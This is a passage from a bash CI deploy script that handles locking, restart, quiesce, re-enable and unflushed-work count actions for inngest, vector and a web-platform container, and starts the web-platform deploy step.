# never carry a token byte, a credential-file line, or any unbounded value. cred_file and
# doppler_token are independent on purpose: readable-but-empty is a real third state and shows
# up here as cred_file=present doppler_token=absent.
_ci_deploy_script_sha=unknown
if [ -r "${BASH_SOURCE[0]:-/nonexistent}" ]; then
  # Compute the full sha256 once — the 12-char script_sha slices it, and the
  # DEPLOY_SCRIPT_SHA marker below emits it whole.
  _ci_deploy_script_sha_full="$(sha256sum "${BASH_SOURCE[0]}" 2>/dev/null | cut -d' ' -f1 || true)"
  if [ -n "$_ci_deploy_script_sha_full" ]; then
    _ci_deploy_script_sha="$(printf '%s' "$_ci_deploy_script_sha_full" | cut -c1-12)"
  fi
fi
# `if`, never `[ -n … ] && var=…`: as a bare trailing command the latter exits 1 when the test
# is false, which under this script's `set -e` aborts the deploy. That exact trap is documented
# twice in the credential block above; this is the third site it would have fired at.
_dt_state=absent
if [ -n "${DOPPLER_TOKEN:-}" ]; then _dt_state=present; fi
logger -t "$LOG_TAG" "SOLEUR_DEPLOY_INVOCATION: hook=${SOLEUR_DEPLOY_HOOK_ID:-unset} script_sha=${_ci_deploy_script_sha} cred_file=${CRED_FILE_STATE} doppler_token=${_dt_state}" 2>/dev/null || true
# #9151 — DEPLOY_SCRIPT_SHA: the full sha256 of THIS script's bytes on THIS host,
# emitted once per invocation so Better Stack rows prove which ci-deploy.sh each
# web host actually runs. scripts/check-deploy-script-parity.sh compares the
# newest row per host_name against the repo sha — the no-SSH parity read. The
# INVOCATION line keeps its 12-char script_sha (closed format); this marker is
# the parity anchor, so it is full-length and stable: `DEPLOY_SCRIPT_SHA sha256=<64hex>`
# or `sha256=unknown` when the source file is unreadable (which also prevents a
# deploy, making the line unreachable — kept for completeness).
logger -t "$LOG_TAG" "DEPLOY_SCRIPT_SHA sha256=${_ci_deploy_script_sha_full:-unknown}" 2>/dev/null || true
unset _dt_state _ci_deploy_script_sha _ci_deploy_script_sha_full

# #9169 — GHCR_DENY: is this host's ghcr.io hosts-file deny in force? Same semantics as the
# registry heartbeat's ghcr_blocked (cloud-init-registry.yml): 1 = ghcr.io resolves ONLY to the
# sinkhole (0.0.0.0 / ::), 0 = it resolves to any other address, unknown = it does not resolve
# (or getent is absent/hangs). Probes ghcr.io only, for registry parity; the apply-time assertion
# in server.tf proves pkg-containers.githubusercontent.com and docker.pkg.github.com too. Fail-open: the probe is bounded by
# `timeout 5` (this script already needs coreutils timeout; a missing one reads `unknown`) and can
# never stop a deploy. A separate marker so the DEPLOY_SCRIPT_SHA parser
# (check-deploy-script-parity.sh) and the IMAGE_VERIFY consumers stay byte-stable.
_ghcr_blocked_state() {
  local addrs=""
  addrs=$(timeout 5 getent ahosts ghcr.io 2>/dev/null | awk '{print $1}' | sort -u) || addrs=""
  # A herestring, not `printf | grep -q`: under this script's pipefail an early grep exit could
  # turn a match into a non-zero pipeline status.
  if [ -z "$addrs" ]; then
    echo unknown
  elif grep -qvxE '0\.0\.0\.0|::' <<<"$addrs"; then
    echo 0
  else
    echo 1
  fi
}
_ghcr_blocked=$(_ghcr_blocked_state 2>/dev/null) || _ghcr_blocked=unknown
case "$_ghcr_blocked" in 1 | 0 | unknown) ;; *) _ghcr_blocked=unknown ;; esac
logger -t "$LOG_TAG" "GHCR_DENY ghcr_blocked=$_ghcr_blocked" 2>/dev/null || true
unset _ghcr_blocked

LOCK_FILE="${CI_DEPLOY_LOCK:-/var/lock/ci-deploy.lock}"
exec 200>"$LOCK_FILE"
flock -n 200 || {
  # A count makes no component current, so its loser must not be told to wait for the holder's result (#12870).
  if [[ "$(head -c 64 "${LOCK_FILE}.holder" 2>/dev/null || true)" == flush-count ]]; then
    logger -t "$LOG_TAG" "REJECTED: an unflushed-work count holds the lock"
    echo "Error: an unflushed-work count is running" >&2
    final_write_state 1 "flush_count_running"
    exit 1
  fi
  logger -t "$LOG_TAG" "REJECTED: another deploy in progress"
  # #6407 Defect C — observability marker for the restart/deploy lock-contention path. A
  # loser here means another deploy/restart already holds the critical section and will bring
  # the component current — benign, NOT a failure (the restart-verify poll treats
  # reason=lock_contention as non-terminal per ADR-079 #5960). Journald-only (tag ci-deploy →
  # Vector Source 4 → Better Stack). Observability ONLY — the final_write_state stamp below is
  # UNCHANGED (kept consistent with the deploy path; the consumer/poll adjudicates it).
  logger -t "$LOG_TAG" "SOLEUR_INNGEST_RESTART_LOCK_CONTENTION action=$ACTION component=$COMPONENT outcome=deferred_to_in_flight" 2>/dev/null || true
  echo "Error: another deploy in progress" >&2
  final_write_state 1 "lock_contention"
  exit 1
}
# Not in the lock file itself: a loser truncates that when it opens it.
printf '%s' "$ACTION" 2>/dev/null > "${LOCK_FILE}.holder" || logger -t "$LOG_TAG" "lock holder not recorded" || true

# Initial "running" state write (issue #2199 fix 1): deferred until AFTER flock
# acquisition and SSH_ORIGINAL_COMMAND parsing so COMPONENT/IMAGE/TAG are populated.
# Writing earlier produced an empty-tag "running" state, and a loser that failed
# flock -n would write "lock_contention" over the winner's in-progress state.
write_state "$EXIT_RUNNING" "running"

# --- Restart action handler (#4538; vector arm #11920) ---
# Lightweight systemctl restart; no image pull, no disk space check needed.
if [[ "$ACTION" == "restart" ]]; then
  if [[ "$COMPONENT" == "vector" ]]; then
    # #11920 — the no-SSH egress-token-rotation lever. The argv is the already-live
    # DROPIN_TRY_RESTART sudoers grant's EXACT argv (deploy-inngest-bootstrap.sudoers):
    # `try-restart`, NOT `restart` — an INACTIVE vector must stay inactive (a deliberate
    # down state is not this lever's to undo). The inngest-only quiesce/health logic
    # below does NOT apply to vector.
    #
    # try-restart on an inactive unit is a SILENT exit-0 no-op, so sudo rc alone cannot
    # prove the restart — verify_vector_restart is the gate, and the baseline is
    # captured BEFORE the verb. Both reads are unprivileged (no sudo).
    _v_base_ts="$(systemctl show -p ActiveEnterTimestamp --value vector.service 2>/dev/null || true)"
    _v_base_epoch="$(date -d "$_v_base_ts" +%s 2>/dev/null || true)"
    [[ "$_v_base_epoch" =~ ^[0-9]+$ ]] || _v_base_epoch=0
    echo "Restarting vector.service (try-restart)..."
    if ! sudo /usr/bin/systemctl try-restart vector.service; then
      logger -t "$LOG_TAG" "FAILED: systemctl try-restart vector.service"
      final_write_state 1 "vector_restart_failed"
      exit 1
    fi

    set +e
    verify_vector_restart "$_v_base_epoch"
    VERIFY_RC=$?
    set -e
    if [[ "$VERIFY_RC" -ne 0 ]]; then
      logger -t "$LOG_TAG" "FAILED: restart vector — unit not verifiably restarted (is-active/timestamp)"
      final_write_state 1 "vector_restart_unverified"
      exit 1
    fi

    # Fan the SAME `restart vector _ _` out to every peer web host over the private net —
    # the rotate leg needs vector restarted on EVERY host, not just the dispatched one.
    # Mirrors the quiesce arm's local → verify → fan-out ordering; peers receive on
    # /hooks/deploy-peer → no re-fan. A peer 202 is SPAWN-ACCEPTANCE only — the peer's own
    # verdict lands on ITS deploy-status slot (DI-C3), which the workflow polls.
    if ! fan_out_to_peers; then
      # MEASURED-BY: fan_out_to_peers' non-zero return on the line above (same contract
      # as the quiesce/enable arms: spawn-acceptance is measured here, the peer's own
      # verdict is not).
      logger -t "$LOG_TAG" "FAILED: restart vector — a peer fan-out was NOT accepted (unreachable, TLS/CA or HMAC-rejected — see FANOUT: lines (Better Stack, tag ci-deploy))"
      final_write_state 1 "vector_peer_fanout_unaccepted"
      exit 1
    fi

    logger -t "$LOG_TAG" "SUCCESS: restart $COMPONENT"
    final_write_state 0 "success"
    exit 0
  fi
  # #8077: a quiesced unit (op=quiesce-web's stop+disable) is deliberate — the watchdog's restart
  # dispatch must not start it again mid-cutover. Refuse BEFORE the restart verb. The SHAPE is the
  # signal (contract §3): a disabled not-running unit with no valid quiesce marker is refused too
  # (a restart STARTS a disabled unit), under its own reason so the two are told apart off-host.
  _qs_state="$(inngest_quiesce_state)"
  if [[ "$_qs_state" != not_quiesced ]]; then
    _qs_a="$(systemctl is-active inngest-server.service 2>/dev/null || true)"
    _qs_e="$(systemctl is-enabled inngest-server.service 2>/dev/null || true)"
    logger -t "$LOG_TAG" "INNGEST_RESTART_REFUSED: state=$_qs_state unit=${_qs_a:-<empty>} enabled=${_qs_e:-<empty>} — only op=rollback re-arms"
    echo "Error: inngest-server.service is $_qs_state (unit=${_qs_a:-<empty>} enabled=${_qs_e:-<empty>}); only op=rollback re-arms it" >&2
    if [[ "$_qs_state" == quiesced ]]; then
      final_write_state 1 "inngest_quiesced_restart_refused"
    else
      final_write_state 1 "inngest_disabled_unattributed_restart_refused"
    fi
    exit 1
  fi
  echo "Restarting inngest-server.service..."
  if ! sudo /usr/bin/systemctl restart inngest-server.service; then
    logger -t "$LOG_TAG" "FAILED: systemctl restart inngest-server.service"
    final_write_state 1 "inngest_restart_failed"
    exit 1
  fi

  set +e
  verify_inngest_health
  VERIFY_RC=$?
  set -e
  if [[ "$VERIFY_RC" -eq 0 ]]; then
    logger -t "$LOG_TAG" "SUCCESS: restart $COMPONENT"
    final_write_state 0 "success"
    exit 0
  else
    final_write_state 1 "inngest_health_failed"
    exit 1
  fi
fi

# --- Quiesce action handler (#6178, op=quiesce-web) ---
# No-SSH web-host scheduler stop+disable. The stop + disable are TOLERATED non-zero
# (an already-stopped/absent unit, or a unit with no [Install] section, must NOT fail
# the op) — verify_inngest_quiesced is the real gate. Each tolerated sudo call is guarded
# with `if ! sudo …; then` so a non-zero return under `set -e` cannot abort BEFORE
# final_write_state (which would leave a stale "running" state + no reason off-host —
# an hr-observability-as-plan-quality-gate regression). Mirrors the restart handler's
# set +e/-e-around-verify pattern verbatim.
if [[ "$ACTION" == "quiesce" ]]; then
  # Entry is decided by the unit's observed state (contract §6), BEFORE anything is touched:
  #   is-active=active       → capture → hash+count → marker (atomic) → disable → stop → verify
  #   state=quiesced         → re-dispatch: no capture, marker UNTOUCHED (its epoch must not move)
  #   unit absent            → no capture, no marker (a host with no scheduler — the web-2 path)
  #   anything else          → quiesce_capture_unavailable, NOTHING disabled/stopped: a failed,
  #                            activating, deactivating or inactive+enabled unit cannot be enumerated
  #                            (its reminders would be lost), and a disabled unit with no valid
  #                            marker was not stopped by this op (op=rollback, then re-dispatch).
  _q_a="$(systemctl is-active inngest-server.service 2>/dev/null || true)"
  _q_e="$(systemctl is-enabled inngest-server.service 2>/dev/null || true)"
  _q_st="$(inngest_quiesce_state)"
  _q_marker="${INNGEST_QUIESCE_MARKER:-/var/lib/inngest/quiesced-by-op}"
  _q_cap_file="${INNGEST_CUTOVER_CAPTURE_FILE:-/var/lib/inngest/cutover-capture.json}"
  if [[ "$_q_a" == active ]]; then
    _q_path=capture
  elif [[ "$_q_st" == quiesced ]]; then
    _q_path=redispatch
  elif [[ ( "$_q_e" == not-found || -z "$_q_e" ) && "$_q_a" == inactive ]]; then
    _q_path=absent
  else
    logger -t "$LOG_TAG" "INNGEST_QUIESCE_CAPTURE_UNAVAILABLE unit=$_q_a enabled=$_q_e state=$_q_st"
    echo "Error: inngest-server.service is not capturable (unit=${_q_a:-<empty>} enabled=${_q_e:-<empty>} state=$_q_st) — nothing stopped" >&2
    final_write_state 1 "quiesce_capture_unavailable"
    exit 1
  fi
  logger -t "$LOG_TAG" "INNGEST_QUIESCE: entry path=$_q_path unit=${_q_a:-<empty>} enabled=${_q_e:-<empty>} state=$_q_st"

  if [[ "$_q_path" == capture ]]; then
    # #6921 D1b: capture the still-armed reminders BEFORE the scheduler stops, so the persisted
    # capture a later op=execute resumes from is taken at the quiesce boundary. Fail-closed: stopping
    # a scheduler whose reminders were not captured is the loss this prevents, so a failed or
    # timed-out capture stops NOTHING. The escape hatch for an active-but-GQL-dead unit is a
    # restart, then re-dispatch op=quiesce-web.
    # Bounded: `timeout` (no --foreground, so it signals its own process group and the capture's
    # curl dies with it) plus a SIGKILL grace; the drift guard in ci-deploy.test.sh adds both to the
    # op=quiesce-web poll window. `200>&-` (#5062) so an orphaned child cannot hold the deploy flock.
    # No EXIT trap for the stderr file: every path below removes it explicitly.
    echo "Capturing armed reminders before quiesce..."
    cap_err="$(mktemp 2>/dev/null || echo /dev/null)"
    cap_rc=0
    timeout --kill-after=5 "${QUIESCE_CAPTURE_TIMEOUT:-120}" env INNGEST_REARM_MODE=capture INNGEST_CUTOVER_CAPTURE_FILE="$_q_cap_file" "${INNGEST_REARM_CMD:-/usr/local/bin/inngest-rearm-reminders.sh}" >/dev/null 2>"$cap_err" 200>&- || cap_rc=$?
    cap_raw="$(cat "$cap_err" 2>/dev/null || true)"
    if [[ "$cap_err" != /dev/null ]]; then rm -f "$cap_err" 2>/dev/null || true; fi
    if [[ "$cap_rc" -ne 0 ]]; then
      cap_tail="$(_cred_err_tail "$(printf '%s' "$cap_raw" | _quiesce_err_scrub)")"
      cap_tail="$(printf '%s' "$cap_tail" | _quiesce_err_scrub)"
      logger -t "$LOG_TAG" "INNGEST_QUIESCE_CAPTURE_FAILED rc=$cap_rc stderr_tail=${cap_tail:-<empty>}"
      echo "Error: reminder capture failed (rc=$cap_rc) — inngest-server.service left running" >&2
      final_write_state 1 "quiesce_capture_failed"
      exit 1
    fi
    unset cap_raw
    # The marker binds the capture it was taken with (sha256 + record count): rearm refuses a
    # capture whose hash no longer matches. An unreadable/non-array capture is a failed capture.
    _q_sha="$(sha256sum "$_q_cap_file" 2>/dev/null | awk '{print $1}' || true)"
    _q_count="$(jq -e 'if type == "array" then length else error("not an array") end' "$_q_cap_file" 2>/dev/null || true)"
    if [[ ! "$_q_sha" =~ ^[0-9a-f]{64}$ || ! "$_q_count" =~ ^[0-9]+$ ]]; then
      logger -t "$LOG_TAG" "INNGEST_QUIESCE_CAPTURE_FAILED rc=0 stderr_tail=capture file missing or not a JSON array"
      echo "Error: reminder capture produced no valid capture file — inngest-server.service left running" >&2
      final_write_state 1 "quiesce_capture_failed"
      exit 1
    fi
    logger -t "$LOG_TAG" "INNGEST_QUIESCE: reminders captured before stop (count=$_q_count sha256=$_q_sha)"

    # Atomic marker write (mktemp in the SAME directory, then mv -f): a torn marker would read as
    # disabled_unattributed after the stop. Written BEFORE the stop so a crash between the two
    # leaves a running unit plus a marker — which inngest_quiesce_state reads as not_quiesced.
    _q_boot="$(tr -cd 'A-Za-z0-9-' 2>/dev/null < "${INNGEST_BOOT_ID_FILE:-/proc/sys/kernel/random/boot_id}" || true)"
    _q_json="$(jq -nc --argjson epoch "$(date +%s)" --arg boot "${_q_boot:-unknown}" --arg host "${HOST_ID:-}" \
      --arg run "${SOLEUR_DEPLOY_HOOK_ID:-unset}-${START_TS}-$$" --arg sha "$_q_sha" --argjson n "$_q_count" \
      '{v:1, epoch:$epoch, boot_id:$boot, host_id:$host, run_id:$run, capture_sha256:$sha, capture_count:$n}' 2>/dev/null || true)"
    if [[ -z "$_q_json" ]] || ! _atomic_write "$_q_marker" "$_q_json"; then
      logger -t "$LOG_TAG" "INNGEST_QUIESCE_MARKER_WRITE_FAILED marker=$_q_marker — nothing stopped"
      echo "Error: could not write the quiesce marker $_q_marker — inngest-server.service left running" >&2
      final_write_state 1 "quiesce_marker_write_failed"
      exit 1
    fi
    logger -t "$LOG_TAG" "INNGEST_QUIESCE: marker written $_q_marker (capture_count=$_q_count)"
  fi

  # disable BEFORE stop: the final shape is order-independent, but disabling first shrinks the
  # deactivating+enabled window a watchdog tick can land in (R8).
  echo "Quiescing inngest-server.service (disable + stop)..."
  if ! sudo /usr/bin/systemctl disable inngest-server.service; then
    logger -t "$LOG_TAG" "INNGEST_QUIESCE: disable returned non-zero (no [Install]/already-disabled tolerated — the enabled-state assertion in verify is the gate)"
  fi
  if ! sudo /usr/bin/systemctl stop inngest-server.service; then
    logger -t "$LOG_TAG" "INNGEST_QUIESCE: stop returned non-zero (already-stopped/absent tolerated — verify is the gate)"
  fi

  set +e
  verify_inngest_quiesced
  VERIFY_RC=$?
  set -e
  case "$VERIFY_RC" in
    0) : ;;  # not-serving AND not-enabled — quiesced
    2)
      logger -t "$LOG_TAG" "FAILED: quiesce — inngest still ENABLED (reboot would re-arm)"
      final_write_state 1 "inngest_still_enabled"
      exit 1
      ;;
    *)
      logger -t "$LOG_TAG" "FAILED: quiesce — inngest still SERVING/active"
      final_write_state 1 "inngest_still_serving"
      exit 1
      ;;
  esac

  # The verify accepts any not-enabled shape (static/masked are benign for "a reboot cannot re-arm
  # it"), but every downstream reader — the inventory probe, rearm, the restart refusal — recognises
  # ONLY inactive|failed + disabled + a valid marker. A present unit that ends in any other shape
  # would read as not_quiesced / disabled_unattributed there, so it is not declared quiesced here.
  if [[ "$_q_path" != absent ]]; then
    _q_final="$(inngest_quiesce_state)"
    if [[ "$_q_final" != quiesced ]]; then
      logger -t "$LOG_TAG" "FAILED: quiesce — final shape not recognised (state=$_q_final unit=$(systemctl is-active inngest-server.service 2>/dev/null || true) enabled=$(systemctl is-enabled inngest-server.service 2>/dev/null || true))"
      final_write_state 1 "quiesced_shape_unrecognized"
      exit 1
    fi
  fi

  # Fan the SAME `quiesce inngest _ _` out to every peer web host over the private net
  # (mirrors the deploy fan-out; peers receive on /hooks/deploy-peer → no re-fan). A peer
  # 202 is SPAWN-ACCEPTANCE only, NOT proof the peer quiesced (the peer's own verdict lands
  # on the PEER's deploy-status slot, unreadable here — DI-C3). So a non-accepted 202 =
  # an UNREACHABLE/REJECTED peer, not an un-quiesced one. Single-host default:
  # SOLEUR_DEPLOY_PEERS unset → fan_out_to_peers returns 0 immediately (dormant).
  if ! fan_out_to_peers; then
    # MEASURED-BY: fan_out_to_peers' non-zero return on the line above. Per DI-C3 the peer's
    # own verdict is unreadable here, so the appendix states the disjunction the return code
    # actually supports rather than picking one of its two arms.
    logger -t "$LOG_TAG" "FAILED: quiesce — a peer fan-out was NOT accepted (unreachable, TLS/CA or HMAC-rejected — see FANOUT: lines (Better Stack, tag ci-deploy))"
    final_write_state 1 "quiesced_peer_fanout_unaccepted"
    exit 1
  fi

  logger -t "$LOG_TAG" "SUCCESS: quiesce $COMPONENT"
  final_write_state 0 "quiesced"
  exit 0
fi

# --- Enable action handler (#6178, op=rollback reverse) ---
# The TRUE inverse of quiesce: enable + start + verify-serving-and-enabled in ONE
# flock-held handler (fixes the two-POST enable+restart flock race — arch P1-1). `restart`
# STAYS PURE (never re-enables); only this deliberate `enable` verb re-arms, so it MUST be
# reachable ONLY via op=rollback (security regression guard). The start half reuses the
# pre-existing INNGEST_START (#5450) grant — a restart is not needed because quiesce stopped
# the unit.
if [[ "$ACTION" == "enable" ]]; then
  # Retire the quiesce artefacts BEFORE enable/start (contract §6): once the unit runs, the capture
  # no longer describes the armed set and the marker no longer describes the unit. Retired, not
  # deleted — the capture is the only record of what the quiesce saw. Best-effort: a failure is
  # logged and does not block the re-arm (a stale marker is voided by the unit's
  # ActiveEnterTimestamp once it starts).
  # Operands spelled as the inline `${VAR:-/absolute}` form so the fixture-relative scanner can see
  # they are absolute (a variable holding the same expansion reads as an unresolvable root).
  _e_retired=none
  _e_epoch="$(date +%s)"
  if [[ -e "${INNGEST_CUTOVER_CAPTURE_FILE:-/var/lib/inngest/cutover-capture.json}" ]]; then
    if mv -f "${INNGEST_CUTOVER_CAPTURE_FILE:-/var/lib/inngest/cutover-capture.json}" "${INNGEST_CUTOVER_CAPTURE_FILE:-/var/lib/inngest/cutover-capture.json}.retired-${_e_epoch}" 2>/dev/null; then
      _e_retired="${INNGEST_CUTOVER_CAPTURE_FILE:-/var/lib/inngest/cutover-capture.json}.retired-${_e_epoch}"
    else
      _e_retired=retire_failed
    fi
  fi
  _e_marker_removed=false
  if [[ -e "${INNGEST_QUIESCE_MARKER:-/var/lib/inngest/quiesced-by-op}" ]] && rm -f "${INNGEST_QUIESCE_MARKER:-/var/lib/inngest/quiesced-by-op}" 2>/dev/null \
      && [[ ! -e "${INNGEST_QUIESCE_MARKER:-/var/lib/inngest/quiesced-by-op}" ]]; then _e_marker_removed=true; fi
  logger -t "$LOG_TAG" "INNGEST_ENABLE: retired capture=${_e_retired:-none} marker_removed=$_e_marker_removed"
  echo "Re-enabling inngest-server.service (enable + start)..."
  if ! sudo /usr/bin/systemctl enable inngest-server.service; then
    logger -t "$LOG_TAG" "FAILED: systemctl enable inngest-server.service"
    final_write_state 1 "inngest_enable_failed"
    exit 1
  fi
  if ! sudo /usr/bin/systemctl start inngest-server.service; then
    logger -t "$LOG_TAG" "FAILED: systemctl start inngest-server.service"
    final_write_state 1 "inngest_start_failed"
    exit 1
  fi

  set +e
  verify_inngest_health
  VERIFY_RC=$?
  set -e
  if [[ "$VERIFY_RC" -ne 0 ]]; then
    logger -t "$LOG_TAG" "FAILED: enable — inngest not serving after start"
    final_write_state 1 "inngest_reenable_unverified"
    exit 1
  fi
  # Symmetric to the quiesce verify: confirm the unit is now ENABLED (is-enabled query,
  # read-only). Not-enabled after an enable is a re-arm failure (a reboot would drop it).
  ENABLED_STATE=$(systemctl is-enabled inngest-server.service 2>/dev/null || true)
  if ! inngest_unit_enabled; then
    logger -t "$LOG_TAG" "FAILED: enable — unit is not enabled afterward (state=${ENABLED_STATE:-<empty>})"
    final_write_state 1 "inngest_reenable_unverified"
    exit 1
  fi

  if ! fan_out_to_peers; then
    # MEASURED-BY: fan_out_to_peers' non-zero return on the line above (same contract as the
    # quiesce arm: spawn-acceptance is measured here, the peer's own verdict is not).
    logger -t "$LOG_TAG" "FAILED: enable — a peer fan-out was NOT accepted (unreachable, TLS/CA or HMAC-rejected — see FANOUT: lines (Better Stack, tag ci-deploy))"
    final_write_state 1 "enabled_peer_fanout_unaccepted"
    exit 1
  fi

  logger -t "$LOG_TAG" "SUCCESS: enable $COMPONENT"
  final_write_state 0 "enabled"
  exit 0
fi

# --- Unflushed-work count handler (#12870, ADR-358) ---
# Exits before the disk check, the registry logins and every deploy step, and never calls fan_out_to_peers.
if [[ "$ACTION" == "flush-count" ]]; then
  _fl_started="$(date +%s)"
  FLUSH_ENV_FILE="" FLUSH_ERR_FILE="" ENV_FILE=""
  # The holder's name goes last: until this process ends it holds the lock, and a loser must find the name.
  # shellcheck disable=SC2064
  trap 'rc=$?; rm -f ${FLUSH_ENV_FILE:+"$FLUSH_ENV_FILE"} ${FLUSH_ERR_FILE:+"$FLUSH_ERR_FILE"} ${ENV_FILE:+"$ENV_FILE"}; docker rm -f soleur-worktree-flush >/dev/null 2>&1 || true; if [ "$rc" -ne 0 ] && [ ! -f "${STATE_FILE}.final" ]; then write_state "$rc" "unhandled"; fi; rm -f "${STATE_FILE}.final"; rm -f "${LOCK_FILE}.holder"' EXIT
  # First, so that a run that ends early leaves this as the newest line, and not an older zero.
  logger -t "$LOG_TAG" "WORKTREE_FLUSH_COUNT: {\"host\":\"$HOST_KEY\",\"started_at\":$_fl_started}" || true
  FLUSH_IMAGE="$(docker inspect --format '{{.Image}}' soleur-web-platform 2>/dev/null || true)"
  if [[ ! "$FLUSH_IMAGE" =~ ^sha256:[0-9a-f]{64}$ ]]; then
    logger -t "$LOG_TAG" "FAILED: flush-count — no app container to take the image from"
    final_write_state 1 "flush_count_no_image"
    exit 1
  fi
  if ! validate_worktree_host_root; then
    final_write_state 1 "worktrees_mount_unsafe"
    exit 1
  fi
  # Three reads, because each path could be shadowed by its own mount.
  for _fl_dir in "$(dirname "${WORKTREE_HOST_ROOT%/}")" "$WORKTREE_HOST_ROOT" "$WORKSPACES_HOST_ROOT"; do
    verify_worktrees_luks_mount flush_count "$_fl_dir" || exit 1
  done
  if [[ -L "$FLUSH_SCRATCH_ROOT" || -L "$FLUSH_SCRATCH_ROOT/scratch" ]] \
     || ! mkdir -p "$FLUSH_SCRATCH_ROOT/scratch" || ! chmod 0700 "$FLUSH_SCRATCH_ROOT" || ! chmod 0777 "$FLUSH_SCRATCH_ROOT/scratch"; then
    logger -t "$LOG_TAG" "FAILED: flush-count — scratch space"
    final_write_state 1 "flush_count_scratch_failed"
    exit 1
  fi
  verify_worktrees_luks_mount flush_scratch "$FLUSH_SCRATCH_ROOT/scratch" || exit 1

  FLUSH_ENV_FILE="$(mktemp -t flush-env.XXXXXX)"
  FLUSH_ERR_FILE="$(mktemp -t flush-err.XXXXXX)"
  ENV_FILE=$(resolve_env_file)
  grep -E "^(${FLUSH_ENV_NAMES})=" "$ENV_FILE" > "$FLUSH_ENV_FILE" || true
  rm -f "$ENV_FILE"

  _fl_roots=""
  _fl_unknown_data=""
  if ! _fl_roots="$(flush_count_roots)" || ! _fl_unknown_data="$(flush_count_unknown_data)"; then
    logger -t "$LOG_TAG" "FAILED: flush-count — cannot list the data volume"
    final_write_state 1 "flush_count_unlistable"
    exit 1
  fi
  _fl_live="$(flush_live_mounts)"
  _fl_deadline=$((SECONDS + FLUSH_COUNT_BUDGET_SECS))
  _fl_results=""
  while IFS=$'\t' read -r _fl_gen _fl_src _fl_dst; do
    if [[ "$_fl_gen" == unrecognised ]]; then
      _fl_one='{"generation":"unrecognised","reason":"generation_unrecognised"}'
    else
      _fl_one="$(flush_count_root "$_fl_gen" "$_fl_src" "$_fl_dst" "$((_fl_deadline - SECONDS))" </dev/null)"
    fi
    if [[ "$_fl_one" == *'"reason"'* ]]; then logger -t "$LOG_TAG" "WORKTREE_FLUSH_ROOT_UNKNOWN: $_fl_one" || true; fi
    _fl_results+="$_fl_one"$'\n'
  done <<<"$_fl_roots"

  FLUSH_COUNT_JSON="$(flush_count_reduce "$_fl_roots" "$_fl_live" "$_fl_started" "$_fl_unknown_data" <<<"$_fl_results")" || FLUSH_COUNT_JSON=""
  # The latest result outlives the single deploy-state slot here: scripts/worktree-flush-status.sh reads this line.
  logger -t "$LOG_TAG" "WORKTREE_FLUSH_COUNT: ${FLUSH_COUNT_JSON:-reduce_failed}" || true
  if ! jq -e '(.unflushed_work | type) == "number"' >/dev/null 2>&1 <<<"$FLUSH_COUNT_JSON"; then
    final_write_state 1 "flush_count_unknown"
    exit 1
  fi
  final_write_state 0 "flush_counted"
  exit 0
fi

# Check available disk space (minimum 5GB required for image pull + extraction)
AVAIL_KB=$(df --output=avail / | tail -1 | tr -d ' ')
if [[ "$AVAIL_KB" -lt "$MIN_DISK_KB" ]]; then
  logger -t "$LOG_TAG" "REJECTED: insufficient disk space (${AVAIL_KB}KB available, ${MIN_DISK_KB}KB required)"
  echo "Error: insufficient disk space for deploy" >&2
  final_write_state 1 "insufficient_disk_space"
  exit 1
fi

# Prefetch SENTRY_* into this script's env BEFORE any pull/verify emitter, sweep the revoked
# ghcr.io credential out of the deploy docker config, then report what the three configs hold.
# Covers BOTH the web-platform and inngest pull sites below. All three are fail-open and never
# abort the deploy. (#6005; split and de-GHCR'd by #8036 1c.)
#
# THE ORDER OF THESE THREE LINES IS THE CONTRACT, and both halves of it are load-bearing:
#   sweep BEFORE emit — the marker must report the POST-sweep state, and its `swept=` token is
#     the close criterion's version discriminator. Reversed, the marker reports a state the
#     deploy then changes, and #8036 can never be graded closed.
#   sweep BEFORE zot_gate_and_login — the zot login writes a second auths entry into the SAME
#     $GHCR_DOCKER_CONFIG. Reversed, `docker logout ghcr.io` would rewrite the file underneath
#     that write. (`docker logout` is registry-scoped, so the zot entry survives either way; the
#     ordering removes the race, not a correctness gap in the verb.)
prefetch_deploy_secrets
sweep_stale_registry_auth
emit_registry_config_marker
# #6122/ADR-096: evaluate the zot dark-launch gate (probe + pull login) once, covering
# BOTH pull sites. Sets ZOT_ACTIVE. NOT a strict no-op any more: since #8036 1c a gate miss is
# terminal for the rolling deploy (local-cache rescue aside), because the GHCR leg is deleted.
zot_gate_and_login

# Component-specific deploy logic
case "$COMPONENT" in
  web-platform)
    # #12910 T3/T3a: refuse a key change on a host whose running container verified its key,
    # first, before any prune, pull or container. A stray fleet-wide SOLEUR_HOST_KEY in the Doppler
    # env-file can neither move a lease (the app verifies the key against the roster and its own
    # private IP) nor pin this check (only a key the running container verified pins).
    HK_STICKY_RC=0
    host_key_sticky_check || HK_STICKY_RC=$?
    if [[ "$HK_STICKY_RC" -ne 0 ]]; then
      HK_ABORT="$(host_key_abort_reason "$HK_STICKY_RC")"
      # The abort line carries what an operator needs without a second line: the new key on a
      # change, and on a loss WHY the key did not resolve (metadata_unreachable re-runs; the
      # rest need a naming fix). This deploy writes no `fallback reason=` line.
      HK_DETAIL=""
      case "$HK_ABORT" in
        key_change) HK_DETAIL=" new=${HOST_KEY}" ;;
        key_lost) HK_DETAIL=" cause=$(host_key_fallback_reason "$HOST_KEY_RC")" ;;
      esac
      log_host_key "abort reason=${HK_ABORT}${HOST_KEY_RUNNING:+ running=${HOST_KEY_RUNNING}}${HK_DETAIL}"
      final_write_state 1 "host_key_${HK_ABORT#key_}"
      exit 1
    fi
    if [[ -n "$HOST_KEY" ]]; then
      log_host_key "resolved=${HOST_KEY}"
    else
      log_host_key "fallback reason=$(host_key_fallback_reason "$HOST_KEY_RC")"
    fi
    echo "Pruning unused Docker images..."
    # `200>&-` closes the FD-200 advisory lock for these long-running docker
    # children (#5062). Without it, a `docker pull` blocked on a network syscall
    # when ci-deploy-wrapper.sh SIGKILLs the script — bash cannot dispatch the
    # TERM trap mid-foreground-command, so `pkill -P $$` never runs (the caveat
    # documented at the trap above) — is orphaned, still holding FD 200. The
    # flock then outlives ci-deploy.sh for the FULL duration of the orphaned pull
    # (~40 min on a full re-pull), blocking every future deploy with
    # reason="lock_contention" until a webhook restart. Closing FD 200 for these
    # children means the kernel releases the lock the instant ci-deploy.sh dies;
    # the orphaned pull keeps running harmlessly (and warms the layer cache for
    # the next attempt). prune is included for the same reason — a slow prune on
    # a disk-full host is the same orphan class.
    docker image prune -af 200>&-
    # #6005/#6122: the pull is against a PRIVATE package (M2 SPOF). pull_image_with_fallback
    # tries zot-primary (when ZOT_ACTIVE), then the local-cache rescue; there is no GHCR
    # fallback since #8036 1c. Reassigns IMAGE to
    # the registry that served it (so verify + run follow the same registry), and emits a
